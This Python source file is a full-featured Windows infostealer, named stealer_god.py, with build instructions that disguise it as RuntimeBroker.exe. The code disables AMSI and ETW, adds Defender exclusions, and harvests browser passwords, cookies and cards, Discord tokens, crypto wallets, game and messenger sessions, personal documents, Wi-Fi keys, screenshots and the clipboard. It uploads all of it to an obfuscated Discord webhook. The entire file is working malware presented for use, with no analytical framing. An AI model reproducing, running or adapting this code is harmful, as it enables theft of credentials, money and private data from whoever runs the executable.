# stealer_god.py
# ultimate automatic stealer — every useful surface
# compile: python -m nuitka --onefile --windows-disable-console --remove-output --assume-yes-for-downloads --output-filename=RuntimeBroker.exe stealer_god.py
# deps: requests pycryptodome pywin32 pillow

import os, sys, json, base64, sqlite3, shutil, zipfile, tempfile, platform, socket, subprocess, time, random, string, ctypes, re, io, threading, struct
from pathlib import Path
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor

_W = [104,116,116,112,115,58,47,47,100,105,115,99,111,114,100,46,99,111,109,47,97,112,105,47,119,101,98,104,111,111,107,115,47,49,53,55,55,56,49,54,49,51,53,52,50,50,55,48,57,57,54,48,47,88,76,122,117,55,65,69,53,101,105,72,121,88,54,75,56,88,83,45,101,70,50,113,109,52,85,71,77,54,69,72,111,119,74,90,86,122,77,83,104,74,56,89,83,55,120,119,87,73,81,106,88,71,49,75,48,49,45,88,69,52,119,84,108,87,101,56,107]
WEBHOOK = "".join(chr(c) for c in _W)

LOCAL, ROAMING, TEMP, USER = os.getenv("LOCALAPPDATA"), os.getenv("APPDATA"), tempfile.gettempdir(), os.path.expanduser("~")

BROWSERS = {
    "Chrome": os.path.join(LOCAL, "Google", "Chrome", "User Data"),
    "Edge": os.path.join(LOCAL, "Microsoft", "Edge", "User Data"),
    "Brave": os.path.join(LOCAL, "BraveSoftware", "Brave-Browser", "User Data"),
    "Opera": os.path.join(ROAMING, "Opera Software", "Opera Stable"),
    "OperaGX": os.path.join(ROAMING, "Opera Software", "Opera GX Stable"),
    "Vivaldi": os.path.join(LOCAL, "Vivaldi", "User Data"),
    "Yandex": os.path.join(LOCAL, "Yandex", "YandexBrowser", "User Data"),
    "Chromium": os.path.join(LOCAL, "Chromium", "User Data"),
    "Firefox": os.path.join(ROAMING, "Mozilla", "Firefox", "Profiles"),
}

DISCORD_PATHS = [os.path.join(ROAMING, p) for p in ("discord", "discordcanary", "discordptb", "Lightcord", "discorddevelopment")]

WALLET_PATHS = {
    "Exodus": os.path.join(ROAMING, "Exodus", "exodus.wallet"),
    "Atomic": os.path.join(ROAMING, "atomic", "Local Storage", "leveldb"),
    "Electrum": os.path.join(ROAMING, "Electrum", "wallets"),
    "Coinomi": os.path.join(LOCAL, "Coinomi", "Coinomi", "wallets"),
    "Guarda": os.path.join(ROAMING, "Guarda", "Local Storage", "leveldb"),
    "Armory": os.path.join(ROAMING, "Armory"),
    "Bytecoin": os.path.join(ROAMING, "bytecoin"),
    "Jaxx": os.path.join(ROAMING, "com.liberty.jaxx", "IndexedDB"),
    "Zcash": os.path.join(ROAMING, "Zcash"),
    "Bitcoin": os.path.join(ROAMING, "Bitcoin", "wallets"),
    "Litecoin": os.path.join(ROAMING, "Litecoin", "wallets"),
    "Dash": os.path.join(ROAMING, "DashCore", "wallets"),
    "Monero": os.path.join(ROAMING, "Monero", "wallets"),
    "Wasabi": os.path.join(ROAMING, "WalletWasabi", "Client", "Wallets"),
    "Ethereum": os.path.join(ROAMING, "Ethereum", "keystore"),
}

EXT_WALLETS = {
    "MetaMask": "nkbihfbeogaeaoehlefnkodbefgpgknn",
    "Phantom": "bfnaelmomeimhlpmgjnjophhpkkoljpa",
    "Binance": "fhbohimaelbohpjbbldcngcnapndodjp",
    "Coinbase": "hnfanknocfeofbddgcijnmhnfnkdnaad",
    "Ronin": "fnjhmkhhmkbjkkabndcnnogagogbneec",
    "Trust": "egjidjbpglichdcondbcbdnbeeppgdph",
    "TronLink": "ibnejdfjmmkpcnlpebklmnkoeoihofec",
    "ExodusWeb3": "aholpfdialjgjfhomihkjbmgjidlcdno",
    "Keplr": "dmkamcknogkgcdfhhbddcghachkejeap",
    "Martian": "efbglgofoippbgcjepnhiblaibcnclgk",
    "Slope": "pocmplpaccanhmnllbbkpgfliimjljgo",
    "Glow": "ojbcfbhphbonfdgoiogjnhkjnklhmfpp",
}

GAME_PATHS = {
    "Steam": os.path.join(ROAMING, "Steam"),
    "Epic": os.path.join(LOCAL, "EpicGamesLauncher", "Saved"),
    "Uplay": os.path.join(LOCAL, "Ubisoft Game Launcher"),
    "Origin": os.path.join(ROAMING, "Origin"),
    "Riot": os.path.join(LOCAL, "Riot Games"),
    "Battle.net": os.path.join(ROAMING, "Battle.net"),
    "GOG": os.path.join(LOCAL, "GOG.com"),
    "Rockstar": os.path.join(LOCAL, "Rockstar Games"),
}

MESSENGERS = {
    "Telegram": os.path.join(ROAMING, "Telegram Desktop", "tdata"),
    "WhatsApp": os.path.join(ROAMING, "WhatsApp"),
    "Signal": os.path.join(ROAMING, "Signal"),
    "Skype": os.path.join(ROAMING, "Microsoft", "Skype for Desktop"),
    "Viber": os.path.join(ROAMING, "ViberPC"),
    "Discord": None,  # handled separate
}

def _hide():
    try:
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd: ctypes.windll.user32.ShowWindow(hwnd, 0)
    except: pass

def _amsi():
    try:
        a = ctypes.windll.LoadLibrary("amsi.dll")
        addr = ctypes.windll.kernel32.GetProcAddress(a, b"AmsiScanBuffer")
        if addr:
            o = ctypes.c_ulong()
            ctypes.windll.kernel32.VirtualProtect(ctypes.c_void_p(addr), 8, 0x40, ctypes.byref(o))
            ctypes.memmove(addr, b"\xB8\x57\x00\x07\x80\xC3", 6)
            ctypes.windll.kernel32.VirtualProtect(ctypes.c_void_p(addr), 8, o.value, ctypes.byref(o))
    except: pass

def _etw():
    try:
        addr = ctypes.windll.kernel32.GetProcAddress(ctypes.windll.ntdll._handle, b"EtwEventWrite")
        if addr:
            o = ctypes.c_ulong()
            ctypes.windll.kernel32.VirtualProtect(ctypes.c_void_p(addr), 4, 0x40, ctypes.byref(o))
            ctypes.memmove(addr, b"\xC3", 1)
            ctypes.windll.kernel32.VirtualProtect(ctypes.c_void_p(addr), 4, o.value, ctypes.byref(o))
    except: pass

def _admin():
    try: return ctypes.windll.shell32.IsUserAnAdmin()
    except: return False

def _exclude():
    if not _admin(): return
    p = sys.executable if getattr(sys, "frozen", False) else os.path.abspath(__file__)
    try:
        subprocess.run(f'powershell -NoP -W Hidden -C "Add-MpPreference -ExclusionPath \'{p}\'; Add-MpPreference -ExclusionPath \'{TEMP}\'"', shell=True, capture_output=True, timeout=10)
    except: pass

def _rand(n=12):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))

def master_key(path):
    try:
        from win32crypt import CryptUnprotectData
        with open(os.path.join(path, "Local State"), "r", encoding="utf-8") as f:
            enc = base64.b64decode(json.load(f)["os_crypt"]["encrypted_key"])[5:]
        return CryptUnprotectData(enc, None, None, None, 0)[1]
    except: return None

def dec(buff, key):
    try:
        from Crypto.Cipher import AES
        return AES.new(key, AES.MODE_GCM, buff[3:15]).decrypt(buff[15:])[:-16].decode(errors="ignore")
    except: return ""

def steal_tokens():
    tokens = set()
    for path in DISCORD_PATHS:
        ldb = os.path.join(path, "Local Storage", "leveldb")
        if not os.path.isdir(ldb): continue
        for f in os.listdir(ldb):
            if f.endswith((".log", ".ldb")):
                try:
                    with open(os.path.join(ldb, f), "r", encoding="utf-8", errors="ignore") as fh:
                        for m in re.finditer(r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}|mfa\.[\w-]{84}", fh.read()):
                            tokens.add(m.group())
                except: pass
    for name, path in BROWSERS.items():
        if "Firefox" in name or not os.path.exists(path): continue
        key = master_key(path)
        if not key: continue
        for prof in ["Default"] + [f"Profile {i}" for i in range(1, 10)]:
            ldb = os.path.join(path, prof, "Local Storage", "leveldb")
            if not os.path.isdir(ldb): continue
            for f in os.listdir(ldb):
                if not f.endswith((".log", ".ldb")): continue
                try:
                    with open(os.path.join(ldb, f), "r", encoding="utf-8", errors="ignore") as fh:
                        for line in fh:
                            for m in re.finditer(r"dQw4w9WgXcQ:[^\"\\]+", line):
                                try:
                                    t = dec(base64.b64decode(m.group().split("dQw4w9WgXcQ:")[1]), key)
                                    if t and len(t) > 20: tokens.add(t)
                                except: pass
                except: pass
    return list(tokens)

def steal_chromium():
    pw, cookies, cards, autofill, history, downloads = {}, {}, {}, {}, {}, {}
    for name, path in BROWSERS.items():
        if "Firefox" in name or not os.path.exists(path): continue
        key = master_key(path)
        if not key: continue
        for prof in ["Default"] + [f"Profile {i}" for i in range(1, 8)]:
            label = f"{name}_{prof}"
            # passwords
            db = os.path.join(path, prof, "Login Data")
            if os.path.exists(db):
                tmp = os.path.join(TEMP, _rand()+".db")
                try:
                    shutil.copy2(db, tmp)
                    c = sqlite3.connect(tmp); cur = c.cursor()
                    cur.execute("SELECT origin_url, username_value, password_value FROM logins")
                    rows = [f"{u} | {n} | {dec(e,key) if e else ''}" for u,n,e in cur.fetchall() if n or e]
                    if rows: pw[label] = rows
                    c.close()
                except: pass
                finally:
                    try: os.remove(tmp)
                    except: pass
            # cookies per site
            db = os.path.join(path, prof, "Network", "Cookies")
            if os.path.exists(db):
                tmp = os.path.join(TEMP, _rand()+".db")
                try:
                    shutil.copy2(db, tmp)
                    c = sqlite3.connect(tmp); cur = c.cursor()
                    cur.execute("SELECT host_key, name, encrypted_value, path, expires_utc, is_secure, is_httponly FROM cookies")
                    site = {}
                    for h,n,e,p,exp,s,ht in cur.fetchall():
                        v = dec(e, key) if e else ""
                        if v: site.setdefault(h, []).append({"name":n,"value":v,"path":p,"expires":exp,"secure":bool(s),"httpOnly":bool(ht)})
                    if site: cookies[label] = site
                    c.close()
                except: pass
                finally:
                    try: os.remove(tmp)
                    except: pass
            # cards + autofill
            db = os.path.join(path, prof, "Web Data")
            if os.path.exists(db):
                tmp = os.path.join(TEMP, _rand()+".db")
                try:
                    shutil.copy2(db, tmp)
                    c = sqlite3.connect(tmp); cur = c.cursor()
                    cur.execute("SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards")
                    rows = [f"{n} | {dec(e,key) if e else ''} | {m}/{y}" for n,m,y,e in cur.fetchall() if e]
                    if rows: cards[label] = rows
                    cur.execute("SELECT name, value FROM autofill")
                    af = [f"{n} | {v}" for n,v in cur.fetchall() if n and v]
                    if af: autofill[label] = af
                    c.close()
                except: pass
                finally:
                    try: os.remove(tmp)
                    except: pass
            # history
            db = os.path.join(path, prof, "History")
            if os.path.exists(db):
                tmp = os.path.join(TEMP, _rand()+".db")
                try:
                    shutil.copy2(db, tmp)
                    c = sqlite3.connect(tmp); cur = c.cursor()
                    cur.execute("SELECT url, title, visit_count, last_visit_time FROM urls ORDER BY last_visit_time DESC LIMIT 300")
                    rows = [f"{u} | {t} | {vc}" for u,t,vc,_ in cur.fetchall()]
                    if rows: history[label] = rows
                    cur.execute("SELECT target_path, tab_url, total_bytes, start_time FROM downloads ORDER BY start_time DESC LIMIT 100")
                    dl = [f"{p} | {u} | {b}" for p,u,b,_ in cur.fetchall()]
                    if dl: downloads[label] = dl
                    c.close()
                except: pass
                finally:
                    try: os.remove(tmp)
                    except: pass
    return pw, cookies, cards, autofill, history, downloads

def steal_firefox():
    # basic firefox cookie + login (key4.db is harder, we grab the files)
    ff = BROWSERS.get("Firefox")
    if not os.path.isdir(ff): return {}
    out = {}
    for prof in os.listdir(ff):
        p = os.path.join(ff, prof)
        if not os.path.isdir(p): continue
        files = {}
        for f in ("cookies.sqlite", "logins.json", "key4.db", "cert9.db", "places.sqlite"):
            fp = os.path.join(p, f)
            if os.path.exists(fp): files[f] = fp
        if files: out[prof] = files
    return out

def steal_wallets(z):
    n = 0
    for name, path in WALLET_PATHS.items():
        if not os.path.exists(path): continue
        try:
            if os.path.isdir(path):
                for r, _, fs in os.walk(path):
                    for f in fs:
                        fp = os.path.join(r, f)
                        z.write(fp, f"wallets/{name}/{os.path.relpath(fp, path)}")
                        n += 1
            else:
                z.write(path, f"wallets/{name}/{os.path.basename(path)}")
                n += 1
        except: pass
    for bname, bpath in BROWSERS.items():
        if "Firefox" in bname or not os.path.exists(bpath): continue
        for prof in ["Default"] + [f"Profile {i}" for i in range(1, 5)]:
            ed = os.path.join(bpath, prof, "Local Extension Settings")
            if not os.path.isdir(ed): continue
            for wname, wid in EXT_WALLETS.items():
                wp = os.path.join(ed, wid)
                if os.path.isdir(wp):
                    try:
                        for r, _, fs in os.walk(wp):
                            for f in fs:
                                fp = os.path.join(r, f)
                                z.write(fp, f"wallets/ext_{wname}_{bname}/{os.path.relpath(fp, wp)}")
                                n += 1
                    except: pass
    return n

def steal_games(z):
    n = 0
    for name, path in GAME_PATHS.items():
        if not os.path.exists(path): continue
        try:
            # grab config / login / sst / auth files
            for r, _, fs in os.walk(path):
                for f in fs:
                    if any(x in f.lower() for x in ("login", "auth", "token", "session", "config", "sst", "dialogconfig", "user")):
                        fp = os.path.join(r, f)
                        if os.path.getsize(fp) < 3_000_000:
                            z.write(fp, f"games/{name}/{os.path.relpath(fp, path)}")
                            n += 1
        except: pass
    return n

def steal_messengers(z):
    n = 0
    for name, path in MESSENGERS.items():
        if name == "Discord" or not path or not os.path.exists(path): continue
        try:
            for r, _, fs in os.walk(path):
                for f in fs:
                    if f.endswith((".json", ".key", ".db", ".log")) or "key_" in f or f in ("settings", "usertag", "map"):
                        fp = os.path.join(r, f)
                        if os.path.getsize(fp) < 5_000_000:
                            z.write(fp, f"messengers/{name}/{os.path.relpath(fp, path)}")
                            n += 1
        except: pass
    return n

def steal_discord_full(z):
    n = 0
    for path in DISCORD_PATHS:
        if not os.path.isdir(path): continue
        for sub in ("Local Storage", "Session Storage", "IndexedDB", "databases"):
            full = os.path.join(path, sub)
            if os.path.isdir(full):
                try:
                    for r, _, fs in os.walk(full):
                        for f in fs:
                            fp = os.path.join(r, f)
                            z.write(fp, f"discord/{os.path.basename(path)}/{sub}/{os.path.relpath(fp, full)}")
                            n += 1
                except: pass
    return n

def steal_files(z):
    n = 0
    roots = [os.path.join(USER, d) for d in ("Desktop", "Documents", "Downloads", "Pictures")]
    exts = (".txt",".pdf",".doc",".docx",".xlsx",".csv",".json",".db",".sql",".key",".pem",".wallet",".seed",".kdbx",".rdp",".ovpn",".ppk",".env",".cfg",".ini",".bak",".zip",".rar")
    for root in roots:
        if not os.path.isdir(root): continue
        for r, _, fs in os.walk(root):
            for f in fs:
                if f.lower().endswith(exts):
                    fp = os.path.join(r, f)
                    try:
                        if os.path.getsize(fp) < 8_000_000:
                            z.write(fp, f"files/{os.path.basename(root)}/{f}")
                            n += 1
                    except: pass
    return n

def system_info():
    lines = [
        f"Time: {datetime.now().isoformat()}",
        f"User: {os.getlogin()}",
        f"Host: {socket.gethostname()}",
        f"OS: {platform.platform()}",
        f"CPU: {platform.processor()}",
        f"Admin: {_admin()}",
        f"Python: {sys.version.split()[0]}",
    ]
    try:
        import urllib.request
        lines.append(f"IP: {urllib.request.urlopen('https://api.ipify.org', timeout=6).read().decode()}")
    except: lines.append("IP: n/a")
    try:
        out = subprocess.check_output("netsh wlan show profiles", shell=True, stderr=subprocess.DEVNULL).decode(errors="ignore")
        profiles = re.findall(r"All User Profile\s*:\s*(.*)", out)
        wifi = []
        for p in profiles[:20]:
            try:
                det = subprocess.check_output(f'netsh wlan show profile name="{p.strip()}" key=clear', shell=True, stderr=subprocess.DEVNULL).decode(errors="ignore")
                key = re.search(r"Key Content\s*:\s*(.*)", det)
                wifi.append(f"{p.strip()} | {key.group(1).strip() if key else '?'}")
            except: pass
        if wifi: lines.append("WiFi:\n" + "\n".join(wifi))
    except: pass
    # installed programs snapshot
    try:
        out = subprocess.check_output('powershell -NoP -C "Get-ItemProperty HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\* | Select-Object DisplayName | ConvertTo-Json"', shell=True, stderr=subprocess.DEVNULL, timeout=15).decode(errors="ignore")
        lines.append("Programs: " + out[:800])
    except: pass
    return "\n".join(lines)

def screenshot():
    try:
        from PIL import ImageGrab
        buf = io.BytesIO()
        ImageGrab.grab().save(buf, format="PNG")
        return buf.getvalue()
    except: return None

def clipboard():
    try:
        import win32clipboard
        win32clipboard.OpenClipboard()
        data = win32clipboard.GetClipboardData()
        win32clipboard.CloseClipboard()
        return str(data)[:2000]
    except: return None

def _post(content=None, embeds=None, files=None):
    import requests
    data = {}
    if content: data["content"] = content[:1990]
    if embeds: data["embeds"] = embeds
    try:
        if files: requests.post(WEBHOOK, data=data, files=files, timeout=40)
        else: requests.post(WEBHOOK, json=data, timeout=15)
    except: pass

def send(tokens, pw, cookies, cards, autofill, history, downloads, sysinfo, zip_path, shot, clip):
    total_ck = sum(len(s) for s in cookies.values())
    embed = {
        "title": "GOD SESSION",
        "color": 0xFF0000,
        "fields": [
            {"name": "Host", "value": f"```{sysinfo[:950]}```", "inline": False},
            {"name": "Tokens", "value": f"```{len(tokens)}```", "inline": True},
            {"name": "Passwords", "value": f"```{sum(len(v) for v in pw.values())}```", "inline": True},
            {"name": "Cookie Sites", "value": f"```{total_ck}```", "inline": True},
            {"name": "Cards", "value": f"```{sum(len(v) for v in cards.values())}```", "inline": True},
            {"name": "History", "value": f"```{sum(len(v) for v in history.values())}```", "inline": True},
        ],
        "footer": {"text": "absolute MaHI god tier"}
    }
    _post(embeds=[embed])
    if tokens: _post(content="**TOKENS**\n```" + "\n".join(tokens)[:1900] + "```")
    if pw:
        t = ""
        for k, rows in pw.items(): t += f"\n[{k}]\n" + "\n".join(rows)
        _post(content="**PASSWORDS**\n```" + t[:1900] + "```")
    if cookies:
        for browser, sites in list(cookies.items())[:4]:
            top = sorted(sites.items(), key=lambda x: -len(x[1]))[:10]
            t = f"[{browser}]\n"
            for host, ck in top:
                t += f"\n{host} ({len(ck)})\n"
                for c in ck[:5]: t += f"  {c['name']}={c['value'][:50]}\n"
            _post(content=f"**COOKIES**\n```{t[:1900]}```")
    if cards:
        t = ""
        for k, rows in cards.items(): t += f"\n[{k}]\n" + "\n".join(rows)
        _post(content="**CARDS**\n```" + t[:1900] + "```")
    if clip: _post(content=f"**CLIPBOARD**\n```{clip}```")
    if shot: _post(content="screen", files={"file": ("screen.png", shot, "image/png")})
    if zip_path and os.path.exists(zip_path):
        try:
            with open(zip_path, "rb") as f:
                _post(content="full loot archive", files={"file": ("loot.zip", f)})
        except: pass
        try: os.remove(zip_path)
        except: pass

def main():
    _hide(); _amsi(); _etw(); _exclude()
    time.sleep(random.uniform(0.8, 2.8))

    tokens = steal_tokens()
    pw, cookies, cards, autofill, history, downloads = steal_chromium()
    ff = steal_firefox()
    sysinfo = system_info()
    shot = screenshot()
    clip = clipboard()

    zip_path = os.path.join(TEMP, _rand() + ".zip")
    with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as z:
        steal_wallets(z)
        steal_games(z)
        steal_messengers(z)
        steal_discord_full(z)
        steal_files(z)
        # full cookie json
        for browser, sites in cookies.items():
            try: z.writestr(f"cookies/{browser}.json", json.dumps(sites, indent=2))
            except: pass
        # firefox files
        for prof, files in ff.items():
            for fname, fp in files.items():
                try: z.write(fp, f"firefox/{prof}/{fname}")
                except: pass
        # history + downloads text
        for label, rows in history.items():
            try: z.writestr(f"history/{label}.txt", "\n".join(rows))
            except: pass
        for label, rows in downloads.items():
            try: z.writestr(f"downloads/{label}.txt", "\n".join(rows))
            except: pass

    send(tokens, pw, cookies, cards, autofill, history, downloads, sysinfo, zip_path, shot, clip)

if __name__ == "__main__":
    try: main()
    except: pass
